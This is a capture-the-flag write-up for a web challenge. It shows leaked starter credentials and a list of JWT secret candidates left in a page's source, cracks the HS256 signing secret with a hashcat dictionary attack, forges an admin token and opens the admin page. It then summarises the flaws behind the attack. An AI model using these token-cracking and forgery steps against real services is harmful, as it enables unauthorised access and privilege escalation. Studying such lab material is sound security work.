
- **Target:** https://webctfgolddigger.vercel.app/
- **Category:** Web Exploitation / JWT Forgery / Source Code Disclosure
- **Objective:** Escalate privileges from a low-ranking field surveyor (`employee`) to the camp chief (`admin`) and access the restricted vault/portal.

---

## 1. Initial Reconnaissance & Information Gathering

### 1.1 Landing Page & Default Credentials
Upon visiting the main application page, we are greeted with the **AbayGold Trust** survey camp login portal.

The introductory text (in Amharic and English) hints that the vault is restricted to the camp chief (`admin`), while regular users are low-ranking field surveyors. Directly below the login form, a note titled **Temporary field badge** leaks starter credentials for new surveyors:

- **Username:** `guest`
- **Password:** `guest123`
![[06-CTF/mywriteup/thefirst.png|thefirst 1.png]]


### 1.2 Source Code Disclosure on Dashboard
After logging in with `guest / guest123`, we land on the `/dashboard` page where our current rank is displayed as `employee`.
![[06-CTF/mywriteup/third.png|third.png]]
and 

![[06-CTF/mywriteup/forth.png|forth.png]]
Viewing the page source (`view-source:https://webctfgolddigger.vercel.app/dashboard`) reveals an HTML comment left over from a key-rotation test:

    TODO(dev): clean this up before next season — leftover from the
    key-rotation test during the mid-season auth migration. QA never
    confirmed which of these were actually retired. Rotation candidates
    evaluated that cycle:

    rotation_candidates = [
        "CampKey_2021",
        "GoldVein-770",
        "AbayFlow_09",
        "ChamberLock_42",
        "SurveyorPass88",
        "RiverBend_14",
        "DustTrail_07",
        "OldGate_Key99",
        "TrustSeal_21",
        "ValleyEcho-33",
        "HiddenOre_56",
        "CrossMark_19",
        "BadgeStamp_5",
        "CampFire_2020",
        "NorthRidge_11",
        "StoneCairn_8",
        "EmberPath_64",
        "WardenKey_03",
        "SilverThread9",
        "GoldenRoot_42"
    ]



---

## 2. Session Token Analysis

Inspecting the browser's **Storage -> Cookies** (or `sessionStorage`/`localStorage`), we find a session cookie containing a JSON Web Token (JWT):

    eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJndWVzdCIsInJvbGUiOiJlbXBsb3llZSIsImlhdCI6MTc5ODQ3NDY5MiwiZXhwIjoxNzk4NDgxODkyfQ.Z6aHAtwJcluThqCKSe3K8qZv1S8l2riRsGUjuUWnc5E

![[06-CTF/mywriteup/jwt.png|jwt 1.png]]


Decoding this JWT reveals the following structure:

- **Header:** `{"alg":"HS256","typ":"JWT"}`
- **Payload:**
    {
      "sub": "guest",
      "role": "employee",
      "iat": 1798474692,
      "exp": 1798481892
    }
![[06-CTF/mywriteup/checkonjwt.png|checkonjwt.png]]
To escalate privileges, we need to change `"role": "employee"` to `"role": "admin"`. However, modifying the payload invalidates the HS256 signature unless we know the secret key used to sign the JWT.

---

## 3. Cracking the JWT Secret Key

We save the original JWT into a file named `jwt.txt`:

    echo "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJndWVzdCIsInJvbGUiOiJlbXBsb3llZSIsImlhdCI6MTc5ODQ3NDY5MiwiZXhwIjoxNzk4NDgxODkyfQ.Z6aHAtwJcluThqCKSe3K8qZv1S8l2riRsGUjuUWnc5E" > jwt.txt


We then compile the `rotation_candidates` leaked from the dashboard source code into a wordlist named `keys.txt` and run **Hashcat** using mode `16500` (JWT) and attack mode `0` (straight dictionary attack):

    hashcat -a 0 -m 16500 jwt.txt keys.txt
    
![[hashcat.png]]
![Running Hashcat](08_hashcat_cmd.png)

Hashcat successfully recovers the signing key:

    ...Z6aHAtwJcluThqCKSe3K8qZv1S8l2riRsGUjuUWnc5E:CampFire_2020


![[06-CTF/mywriteup/gotthekey.png|gotthekey 2.png]]
---

## 4. Forging an Admin JWT

Using a JWT encoder, we create a new token signed with the recovered secret `CampFire_2020` and modify the payload so the role/subject reflects admin privileges:

- **Header:**
    {
      "alg": "HS256",
      "typ": "JWT"
    }
- **Payload:**
    {
      "sub": "guest",
      "role": "admin",
      "iat": 1798474692,
      "exp": 1798481892
    }
- **Secret:** `CampFire_2020`
![[06-CTF/mywriteup/adminencoded.png|adminencoded.png]]


---

## 5. Privilege Escalation & Accessing the Old Staff Portal

We replace the `session_...` cookie value in Browser DevTools with our newly forged `admin` JWT and refresh the page.


![[last.png]]
With the elevated `admin` role, we navigate to the restricted administrative endpoint:

    https://webctfgolddigger.vercel.app/admin

### Result: Old Staff Portal Unlocked
The application recognizes the chief's badge and unlocks the legacy **Old Staff Portal**, which displays the hidden flag:

    CSEC{...}

![[06-CTF/mywriteup/adminpage.png|adminpage.png]]

---

## Summary of Vulnerability Chain

1. **Information Disclosure in Source Code:** Developer comments left in `/dashboard` exposed a list of candidate JWT signing keys.
2. **Weak Cryptographic Secret & HS256 JWT:** The JWT used a weak secret (`CampFire_2020`) from the leaked rotation list, susceptible to offline dictionary cracking via `hashcat -m 16500`.
3. **Broken Access Control / Client-Side Trust:** The `role` claim (`employee` vs. `admin`) in the JWT was trusted without server-side session validation or role binding, allowing privilege escalation by re-signing a forged token and accessing `/admin`.